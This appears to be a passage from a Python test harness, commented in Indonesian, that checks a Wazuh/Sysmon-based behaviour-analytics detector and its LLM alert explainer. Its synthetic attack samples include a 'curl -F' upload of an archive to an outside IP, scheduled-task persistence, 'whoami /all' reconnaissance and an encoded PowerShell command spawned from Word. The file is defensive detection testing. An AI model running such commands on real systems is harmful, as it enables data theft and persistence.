        features_dict=dict(base_mt_feats, persistence_or_account_mod_count=1), profile_baseline="General_Staff",
        mitre_techniques=[
            {"technique_id": "T1087", "name": "Account Discovery", "tactic": "Discovery", "guard_tier": "hard", "matched_indicator": "whoami /all"},
            {"technique_id": "T1053.005", "name": "Scheduled Task/Job", "tactic": "Persistence", "guard_tier": "hard", "matched_indicator": "schtasks"},
        ],
        forensic_evidence={"sample_command_lines": ["whoami /all", "schtasks /create /tn x"], "triggered_wazuh_rules": ["67027"]},
    )
    mt03_3t = engine.evaluate_windows_v3_profiling(
        features_dict=dict(base_mt_feats, archive_or_nonbrowser_net_count=1), profile_baseline="General_Staff",
        mitre_techniques=[
            {"technique_id": "T1560", "name": "Archive Collected Data", "tactic": "Collection", "guard_tier": "hard", "matched_indicator": "tar"},
            {"technique_id": "T1041", "name": "Exfiltration Over C2", "tactic": "Exfiltration", "guard_tier": "hard", "matched_indicator": "curl -F"},
        ],
        forensic_evidence={"sample_command_lines": ["tar -czf C:\\Temp\\a.zip x", "curl -F f=@a.zip http://1.2.3.4"], "triggered_wazuh_rules": ["67027"]},
    )
    mt03_ok = (
        mt03_2t["hybrid_ensemble"]["combined_risk_score"] >= 85.0
        and mt03_3t["hybrid_ensemble"]["combined_risk_score"] >= 91.2
        and mt03_3t["hybrid_ensemble"]["severity"] == "CRITICAL"
    )
    checks.append((
        "MT-03_multi_tactic_kill_chain_escalation",
        mt03_ok,
        f"2t=({mt03_2t['hybrid_ensemble']['combined_risk_score']},{mt03_2t['hybrid_ensemble']['severity']}) exfil=({mt03_3t['hybrid_ensemble']['combined_risk_score']},{mt03_3t['hybrid_ensemble']['severity']})",
    ))

    # MT-04: Pola Alert #448 (exebox-escape gdrive.exe %TEMP% ambigu + anti-halusinasi LLM "PowerShell tersandi")
    from backend.llm_explainer import (
        _build_deterministic_fallback as _llm_det_fb,
        _build_pretranslated_user_message as _llm_pre_msg,
        _format_mad_human as _llm_fmt_mad,
    )

    f448 = dict(base_mt_feats, recon_or_admin_cmd_count=0, admin_cmd_ratio=0.0, encoded_or_lolbin_count=2, off_hours_events=25, total_events=25)
    fe448 = {
        "sample_command_lines": [r"C:\Users\ANDRA\AppData\Local\Temp\exebox-escape-xyz\exeboxtools\gdrive.exe readonly export 1abc out.md"],
        "triggered_wazuh_rules": ["67027"],
        "observed_processes": ["gdrive.exe"],
        "observed_original_filenames": ["gdrive.exe"],
        "hard_evasion_lolbin_count": 0,
        "ambiguous_temp_exec_count": 2,
    }
    res448 = engine.evaluate_windows_v3_profiling(
        features_dict=f448, profile_baseline="Privileged_Staff", mitre_techniques=[], forensic_evidence=fe448,
    )
    mad448 = [{"feature": "encoded_or_lolbin_count", "observed_value": 2.0, "profile_median": 0.0, "robust_z_score": 20.0}]
    mad448_txt = " ".join(_llm_fmt_mad(mad448, limit=3, hard_evasion_count=0, ambiguous_temp_count=2)).lower()
    pre448_txt = _llm_pre_msg(
        agent_id="WIN-NEW-04", user_id="andra", profile_baseline="Privileged_Staff",
        os_label="windows_v3", window_start="2026-12-28T22:00:00+08:00", sev="NOTICE",
        mitre_techniques=[], mad_items=mad448,
        context={"entity_profile": {"baseline_status": "MATURE", "clean_window_count": 62}},
        untrusted_evidence={
            "sample_command_lines": fe448["sample_command_lines"],
            "hard_evasion_lolbin_count": 0,
            "ambiguous_temp_exec_count": 2,
            "detection_source": "COLD_START_GUARD (windows_v3 Rule + MITRE Profiling)",
        },
    ).lower()
    fb448_txt = _llm_det_fb(
        agent_id="WIN-NEW-04", user_id="andra", profile_baseline="Privileged_Staff",
        pred={"hybrid_ensemble": {"combined_risk_score": 68.0, "severity": "NOTICE", "detection_source": "COLD_START_GUARD"}, "explainability_mad": mad448},
        mitre_techniques=[], forensic=fe448,
        context={"entity_profile": {"baseline_status": "MATURE", "clean_window_count": 62}},
        playbook={}, note_tag="test",
    ).lower()
    mt04_ok = (
        65.0 <= res448["hybrid_ensemble"]["combined_risk_score"] <= 74.0
        and res448["hybrid_ensemble"]["severity"] == "NOTICE"
        and "folder sementara" in mad448_txt
        and "tersandi" not in mad448_txt
        and "lolbin" not in mad448_txt.replace("non-lolbin", "")
        and "ambiguous_temp_exec_count=2" in pre448_txt
        and "bukan powershell tersandi/base64" in pre448_txt
        and "tersandi" not in fb448_txt
        and "base64" not in fb448_txt
        and "powershell" not in fb448_txt
        and "model ml belum aktif" in fb448_txt
    )
    checks.append((
        "MT-04_alert448_temp_ai_agent_no_llm_hallucination",
        mt04_ok,
        f"score=({res448['hybrid_ensemble']['combined_risk_score']},{res448['hybrid_ensemble']['severity']}) mad_ok={'folder sementara' in mad448_txt} fb_clean={'tersandi' not in fb448_txt and 'powershell' not in fb448_txt}",
    ))

    return checks


def run_two_hop_attribution_checks(engine: UEBAInferenceEngine) -> List[Tuple[str, bool, str]]:
    """Two-Hop Deterministic Command Attribution & Rekonstruksi Rantai Perintah (ATTR-01 s/d ATTR-05)."""
    import time as _time
    import pandas as _pd
    from collector.collector_wazuh import CrossOSCollector
    from backend.inference_engine import apply_two_hop_attribution, compute_xgb_tree_contribs
    from backend.llm_explainer import _build_deterministic_fallback, _build_pretranslated_user_message
    from backend.schemas import ForensicEvidence
    from backend.telegram_service import format_critical_alert_message

    checks: List[Tuple[str, bool, str]] = []

    # ATTR-01: 50 perintah rutin + 1 SCHTASKS.exe + 1 biner %TEMP% (plus secret wajib disensor)
    with tempfile.TemporaryDirectory() as td:
        col = CrossOSCollector(state_path=Path(td) / "s.json", rules_path=ROOT_DIR / "config" / "ueba_rules.json")
        for i in range(50):
            total_sec = i * 3
            col.ingest_line(json.dumps({
                "timestamp": f"2026-12-25T10:{total_sec // 60:02d}:{total_sec % 60:02d}.000+0800",
                "agent": {"id": "099", "name": "WIN-NEW-04"},
                "rule": {"id": "67027", "level": 3},
                "data": {"win": {
                    "system": {"eventID": "1", "channel": "Microsoft-Windows-Sysmon/Operational"},
                    "eventdata": {
                        "user": "WIN-NEW-04\\andra",
                        "image": "C:\\Program Files\\Git\\cmd\\git.exe",
                        "parentImage": "C:\\Windows\\explorer.exe",
                        "commandLine": "git.exe status",
                    },
                }},
            }))
        col.ingest_line(json.dumps({
            "timestamp": "2026-12-25T10:14:02.000+0800",
            "agent": {"id": "099", "name": "WIN-NEW-04"},
            "rule": {"id": "67027", "level": 3},
            "data": {"win": {
                "system": {"eventID": "1", "channel": "Microsoft-Windows-Sysmon/Operational"},
                "eventdata": {
                    "user": "WIN-NEW-04\\andra",
                    "image": "C:\\Windows\\System32\\SCHTASKS.exe",
                    "parentImage": "C:\\Program Files\\Acer\\AcerQAAgentSvis.exe",
                    "processId": "8412",
                    "parentProcessId": "3120",
                    "commandLine": "SCHTASKS.exe /CHANGE /TN UbtFrameworkService /ENABLE /P SuperSecretPass123",
                },
            }},
        }))
        col.ingest_line(json.dumps({
            "timestamp": "2026-12-25T10:14:15.000+0800",
            "agent": {"id": "099", "name": "WIN-NEW-04"},
            "rule": {"id": "67027", "level": 3},
            "data": {"win": {
                "system": {"eventID": "1", "channel": "Microsoft-Windows-Sysmon/Operational"},
                "eventdata": {
                    "user": "WIN-NEW-04\\andra",
                    "image": "C:\\Users\\andra\\AppData\\Local\\Temp\\GoogleUpdater\\GeminiSetup.exe",
                    "parentImage": "C:\\Program Files\\Google\\GoogleUpdater.exe",
                    "processId": "9024",
                    "parentProcessId": "4410",
                    "commandLine": "C:\\Users\\andra\\AppData\\Local\\Temp\\GoogleUpdater\\GeminiSetup.exe --silent",
                },
            }},
        }))
        bkey = next(iter(col.open_buckets.keys()))
        p1, _ = col.build_evaluate_payload(col.open_buckets[bkey])
        fe1_model = ForensicEvidence(**p1["forensic_evidence"])
        m1 = map_forensic_to_mitre(fe1_model.model_dump(), p1["features"], "", os_type="windows")
        r1 = engine.evaluate_windows_v3_profiling(
            features_dict=p1["features"], profile_baseline="Privileged_Staff",
            mitre_techniques=m1, forensic_evidence=fe1_model.model_dump(),
        )
        fe1_out = apply_two_hop_attribution(r1, m1, fe1_model.model_dump(), os_type="windows")
        attr1 = fe1_out.get("attributed_commands") or []
        all_cmds_txt = " ".join(str(x.get("cmd") or "") for x in attr1)
        attr01_ok = (
            len(attr1) == 2
            and fe1_out.get("routine_commands_omitted_count") == 50
            and attr1[0]["risk_level"] == "DANGEROUS"
            and "T1053.005" in attr1[0]["mitre_ids"]
            and attr1[1]["risk_level"] == "AMBIGUOUS"
            and "SuperSecretPass123" not in all_cmds_txt
            and fe1_out["command_chains"]["is_coordinated_chain"] is False
            and len(fe1_out["command_chains"]["process_trees"]) == 2
        )
        checks.append((
            "ATTR-01_signal_vs_noise_scrubber_and_pydantic",
            attr01_ok,
            f"attr={len(attr1)} omitted={fe1_out.get('routine_commands_omitted_count')} coord={fe1_out['command_chains']['is_coordinated_chain']} trees={len(fe1_out['command_chains']['process_trees'])}",
        ))

    # ATTR-02: Native TreeSHAP pred_contribs=True pada XGBoost < 50 ms
    t0 = _time.perf_counter()
    f_cols = list(engine.feature_columns)
    x_row = _pd.DataFrame([{c: 0.0 for c in f_cols}])
    if "total_events" in x_row.columns:
        x_row.loc[0, "total_events"] = 120.0
    if "failed_count" in x_row.columns:
        x_row.loc[0, "failed_count"] = 10.0
    contribs = compute_xgb_tree_contribs(engine.xgb_model, x_row, f_cols, top_k=3)
    dt_ms = (_time.perf_counter() - t0) * 1000.0
    attr02_ok = len(contribs) >= 1 and dt_ms < 50.0 and all("feature" in c and "contrib" in c for c in contribs)
    checks.append((
        "ATTR-02_xgb_native_treeshap_pred_contribs",
        attr02_ok,
        f"contribs={len(contribs)} top={contribs[0]['feature'] if contribs else '-'} lat={dt_ms:.2f}ms",
    ))

    # ATTR-03: Rantai terkoordinasi (WINWORD -> cmd -> powershell -enc + whoami /all) vs terpisah (Acer + GoogleUpdater)
    fe_coord = {
        "sample_command_lines": ["powershell.exe -EncodedCommand UwB0AGEAcgB0AA==", "whoami /all"],
        "triggered_wazuh_rules": ["67027"],
        "attributed_commands": [
            {"ts": "10:01:00", "process": "powershell.exe", "parent": "cmd.exe", "cmd": "powershell.exe -EncodedCommand UwB0AGEAcgB0AA==", "triggered_features": ["encoded_or_lolbin_count", "hard_evasion_lolbin_count"], "risk_level": "DANGEROUS"},
            {"ts": "10:02:00", "process": "whoami.exe", "parent": "powershell.exe", "cmd": "whoami /all", "triggered_features": ["recon_or_admin_cmd_count"], "risk_level": "AMBIGUOUS"},
        ],
        "command_chains": {"process_trees": [{"root": "winword.exe", "path": "winword.exe -> cmd.exe -> powershell.exe", "max_risk": "DANGEROUS", "mitre_ids": []}]},
    }
    m_coord = map_forensic_to_mitre(fe_coord, {"total_events": 10, "encoded_or_lolbin_count": 1, "recon_or_admin_cmd_count": 1}, "", os_type="windows")
    r_coord = engine.evaluate_windows_v3_profiling(
        features_dict={"total_events": 10, "encoded_or_lolbin_count": 1, "recon_or_admin_cmd_count": 1},
        profile_baseline="General_Staff", mitre_techniques=m_coord, forensic_evidence=fe_coord,
    )
    out_coord = apply_two_hop_attribution(r_coord, m_coord, fe_coord, os_type="windows")
    attr03_ok = (
        out_coord["command_chains"]["is_coordinated_chain"] is True
        and len(out_coord["command_chains"]["tactic_sequence"]) >= 2
        and attr01_ok
    )
    checks.append((
        "ATTR-03_coordinated_vs_separate_chains",
        attr03_ok,
        f"coord={out_coord['command_chains']['is_coordinated_chain']} tactics={len(out_coord['command_chains']['tactic_sequence'])} sum='{out_coord['command_chains']['chain_summary'][:60]}'",
    ))

    # ATTR-04: Backward compatibility untuk alert lama tanpa attributed_commands / command_chains
    legacy_fe = {"sample_command_lines": ["whoami /all"], "triggered_wazuh_rules": ["67027"]}
    legacy_pred = {
        "isolation_forest": {"raw_score": 0.5, "risk_score": 80.0, "severity": "WARNING"},
        "xgboost": {"risk_score": 80.0, "severity": "WARNING"},
        "hybrid_ensemble": {"combined_risk_score": 80.0, "severity": "WARNING", "detection_source": "LEGACY_TEST"},
        "explainability_mad": [{"feature": "total_events", "observed_value": 20.0, "profile_median": 10.0, "robust_z_score": 5.0}],
    }
    legacy_out = apply_two_hop_attribution(legacy_pred, [], legacy_fe, os_type="windows")
    tg_legacy = format_critical_alert_message(
        user_id="u1", profile_baseline="General_Staff", host="WIN-OLD",
        pred=legacy_pred, mitre_techniques=[], forensic=legacy_fe, alert_id=1,
    )
    fb_legacy = _build_deterministic_fallback(
        agent_id="WIN-OLD", user_id="u1", profile_baseline="General_Staff",
        pred=legacy_pred, mitre_techniques=[], forensic=legacy_fe, context={}, playbook=None,
    )
    attr04_ok = (
        legacy_out.get("attributed_commands") == []
        and "whoami /all" in tg_legacy
        and "whoami /all" in fb_legacy
    )
    checks.append((
        "ATTR-04_legacy_backward_compatibility",
        attr04_ok,
        f"tg_ok={'whoami /all' in tg_legacy} fb_ok={'whoami /all' in fb_legacy}",
    ))

    # ATTR-05: Anti-boundary-split rolling cache ProcessGuid (14:58 -> 15:02) + label window_minutes=15
    with tempfile.TemporaryDirectory() as td:
        col5 = CrossOSCollector(state_path=Path(td) / "s5.json", rules_path=ROOT_DIR / "config" / "ueba_rules.json")
        col5.ingest_line(json.dumps({
            "timestamp": "2026-12-25T14:58:00.000+0800",
            "agent": {"id": "099", "name": "WIN-NEW-04"},
            "rule": {"id": "67027", "level": 3},
            "data": {"win": {
                "system": {"eventID": "1", "channel": "Microsoft-Windows-Sysmon/Operational"},
                "eventdata": {
                    "user": "WIN-NEW-04\\andra",
                    "image": "C:\\Program Files\\Microsoft Office\\WINWORD.EXE",
                    "parentImage": "C:\\Windows\\explorer.exe",
                    "processGuid": "{GUID-CROSS-BOUNDARY-1}",
                    "commandLine": "WINWORD.EXE report.docx",
                },
            }},
        }))
        col5.ingest_line(json.dumps({
            "timestamp": "2026-12-25T15:02:00.000+0800",
            "agent": {"id": "099", "name": "WIN-NEW-04"},
            "rule": {"id": "67027", "level": 3},
            "data": {"win": {
                "system": {"eventID": "1", "channel": "Microsoft-Windows-Sysmon/Operational"},
                "eventdata": {
                    "user": "WIN-NEW-04\\andra",
                    "image": "C:\\Windows\\System32\\powershell.exe",
                    "parentProcessGuid": "{GUID-CROSS-BOUNDARY-1}",
                    "commandLine": "powershell.exe -EncodedCommand UwB0AGEAcgB0AA==",
                },
            }},
        }))
        bkey15 = [k for k in col5.open_buckets.keys() if "T15:00:00" in k][0]
        p15, _ = col5.build_evaluate_payload(col5.open_buckets[bkey15])
        fe15 = dict(p15["forensic_evidence"], window_minutes=15)
        tg15 = format_critical_alert_message(
            user_id="andra", profile_baseline="Privileged_Staff", host="WIN-NEW-04",
            pred=legacy_pred, mitre_techniques=[], forensic=fe15, alert_id=9,
        )
        usr15 = _build_pretranslated_user_message(
            agent_id="WIN-NEW-04", user_id="andra", profile_baseline="Privileged_Staff", os_label="windows_v3",
            window_start="2026-12-25T15:00:00+08:00", sev="CRITICAL", mitre_techniques=[],
            mad_items=[], context={}, untrusted_evidence=fe15,
        )
        linked_parent = (fe15.get("attributed_commands") or [{}])[0].get("parent")
        attr05_ok = (
            linked_parent == "winword.exe"
            and "15 menit" in tg15
            and "15 menit" in usr15
        )
        checks.append((
            "ATTR-05_cross_boundary_lineage_and_window_label",
            attr05_ok,
            f"linked_parent={linked_parent} tg_15m={'15 menit' in tg15} llm_15m={'15 menit' in usr15}",
        ))

    return checks


def main() -> int:
    engine = UEBAInferenceEngine()
    engine.load()

    cfg_checks = run_syntax_and_config_checks()
    suite_a = run_suite_a(engine)
    suite_b = run_suite_b(engine)
    suite_c = run_suite_c(engine)
    unauth_checks = run_win_unauth_bucketing_checks(engine)
    linux_bucket_checks = run_linux_ssh_bucket_and_delete_checks(engine)
    priv_checks = run_win_priv_staff_tolerance_checks(engine)
    dyn_checks = run_dynamic_production_user_checks(engine)
    export_checks = run_dataset_export_pipeline_checks(engine)
    suite_d_checks = run_approve_learn_suite_d_checks(engine)
    stage4b_checks = run_stage4b_maturity_drift_and_ui_checks(engine)
    p3_checks = run_priority3_checks()
    dg_checks = run_dynamic_generalization_checks(engine)
    attr_checks = run_two_hop_attribution_checks(engine)

    print("=== [1] SYNTAX & CONFIG INTEGRITY ===")
    for name, ok, detail in cfg_checks:
        print(f"  [{'PASS' if ok else 'FAIL'}] {name}: {detail}")

    print(f"\n=== [2] SUITE A - FALSE POSITIVE RATE (Target 0/{len(suite_a)}) ===")
    for row in suite_a:
        r = row["res"]
        print(
            f"  [{'PASS' if row['pass'] else 'FAIL'}] {row['id']} | {row['desc']} "
            f"=> score={r['score']:.2f} sev={r['severity']} mitre={r['mitre_ids']} "
            f"quarantined={r['is_quarantined']}"
        )

    print(f"\n=== [3] SUITE B - TRUE POSITIVE RATE (Target {len(suite_b)}/{len(suite_b)}) ===")
    for row in suite_b:
        r = row["res"]
        print(
            f"  [{'PASS' if row['pass'] else 'FAIL'}] {row['id']} | {row['desc']} "
            f"=> score={r['score']:.2f} sev={r['severity']} mitre={r['mitre_ids']} "
            f"quarantined={r['is_quarantined']}"
        )

    print("\n=== [4] SUITE C - ZERO-REGRESSION (Win v2.5 16F + Linux 18F) ===")
    for row in suite_c:
        r = row["res"]
        print(
            f"  [{'PASS' if row['pass'] else 'FAIL'}] {row['id']} | {row['desc']} "
            f"=> score={r['score']:.2f} sev={r['severity']} mitre={r['mitre_ids']} "
            f"quarantined={r['is_quarantined']}"
        )

    cfg_ok = all(ok for _, ok, _ in cfg_checks)
    fp_fails = sum(1 for r in suite_a if not r["pass"])
    tp_passes = sum(1 for r in suite_b if r["pass"])
    reg_ok = all(r["pass"] for r in suite_c)
    unauth_ok = all(ok for _, ok, _ in unauth_checks)
    linux_bucket_ok = all(ok for _, ok, _ in linux_bucket_checks)
    priv_ok = all(ok for _, ok, _ in priv_checks)
    dyn_ok = all(ok for _, ok, _ in dyn_checks)
    export_ok = all(ok for _, ok, _ in export_checks)
    suite_d_ok = all(ok for _, ok, _ in suite_d_checks)
    stage4b_ok = all(ok for _, ok, _ in stage4b_checks)
    p3_ok = all(ok for _, ok, _ in p3_checks)
    dg_ok = all(ok for _, ok, _ in dg_checks)
    attr_ok = all(ok for _, ok, _ in attr_checks)

    print("\n=== [5] WINDOWS UNAUTHENTICATED 4625 BUCKETING ===")
    for name, ok, detail in unauth_checks:
        print(f"  [{'PASS' if ok else 'FAIL'}] {name}: {detail}")

    print("\n=== [6] LINUX 5710 ANTI-FP, SECURITY BUCKET & USER DELETE ===")
    for name, ok, detail in linux_bucket_checks:
        print(f"  [{'PASS' if ok else 'FAIL'}] {name}: {detail}")

    print("\n=== [7] WINDOWS PRIVILEGED_STAFF TOLERANCE & SESSION-WORKER FILTER ===")
    for name, ok, detail in priv_checks:
        print(f"  [{'PASS' if ok else 'FAIL'}] {name}: {detail}")

    print("\n=== [8] DYNAMIC PRODUCTION USERS (ZERO-HARDCODE) & SYSTEM BLOCKLIST ===")
    for name, ok, detail in dyn_checks:
        print(f"  [{'PASS' if ok else 'FAIL'}] {name}: {detail}")

    print("\n=== [9] DATASET EXPORT PIPELINE (DS-02 s/d DS-07) ===")
    for name, ok, detail in export_checks:
        print(f"  [{'PASS' if ok else 'FAIL'}] {name}: {detail}")

    print("\n=== [10] SUITE D - APPROVE & LEARN FEEDBACK LOOP (AL-01 s/d AL-08) ===")
    for name, ok, detail in suite_d_checks:
        print(f"  [{'PASS' if ok else 'FAIL'}] {name}: {detail}")

    print("\n=== [11] TAHAP 4B - DUAL-PIPELINE 18F MATURE, JSD DRIFT & UI CONTRACTS ===")
    for name, ok, detail in stage4b_checks:
        print(f"  [{'PASS' if ok else 'FAIL'}] {name}: {detail}")

    print("\n=== [12] PRIORITAS 3 - DYNAMIC AUDITD, OPENROUTER LLM & OFFLINE READINESS ===")
    for name, ok, detail in p3_checks:
        print(f"  [{'PASS' if ok else 'FAIL'}] {name}: {detail}")

    print("\n=== [13] GENERALISASI DINAMIS (TAHAP A & B — DG-00 s/d DG-09) ===")
    for name, ok, detail in dg_checks:
        print(f"  [{'PASS' if ok else 'FAIL'}] {name}: {detail}")

    print("\n=== [14] TWO-HOP COMMAND ATTRIBUTION & CHAINS (ATTR-01 s/d ATTR-05) ===")
    for name, ok, detail in attr_checks:
        print(f"  [{'PASS' if ok else 'FAIL'}] {name}: {detail}")

    fpr_pct = (fp_fails / len(suite_a)) * 100.0
    tpr_pct = (tp_passes / len(suite_b)) * 100.0
    print("\n=== QUALITY GATE SUMMARY ===")
    print(
        f"Config & Syntax: {'PASS' if cfg_ok else 'FAIL'} | "
        f"FPR Suite A = {fpr_pct:.1f}% ({fp_fails}/{len(suite_a)}), "
        f"TPR Suite B = {tpr_pct:.1f}% ({tp_passes}/{len(suite_b)}), "
        f"Zero-Regression Suite C = {'PASS' if reg_ok else 'FAIL'} | "
        f"Win Unauth 4625 = {'PASS' if unauth_ok else 'FAIL'} | "
        f"Linux 5710 & Bucket = {'PASS' if linux_bucket_ok else 'FAIL'} | "
        f"PrivStaff Tolerance = {'PASS' if priv_ok else 'FAIL'} | "
        f"Dynamic Prod Users = {'PASS' if dyn_ok else 'FAIL'} | "
        f"Dataset Export ML = {'PASS' if export_ok else 'FAIL'} | "
        f"Approve & Learn Suite D = {'PASS' if suite_d_ok else 'FAIL'} | "
        f"Stage 4B Mature/Drift/UI = {'PASS' if stage4b_ok else 'FAIL'} | "
        f"Prioritas 3 = {'PASS' if p3_ok else 'FAIL'} | "
        f"Dynamic Gen (DG) = {'PASS' if dg_ok else 'FAIL'} | "
        f"Two-Hop Attr (ATTR) = {'PASS' if attr_ok else 'FAIL'}"
    )

    overall_ok = (
        cfg_ok
        and fp_fails == 0
        and tp_passes == len(suite_b)
        and reg_ok
        and unauth_ok
        and linux_bucket_ok
        and priv_ok
        and dyn_ok
        and export_ok
        and suite_d_ok
        and stage4b_ok
        and p3_ok
        and dg_ok
        and attr_ok
    )
    return 0 if overall_ok else 1


if __name__ == "__main__":
    raise SystemExit(main())
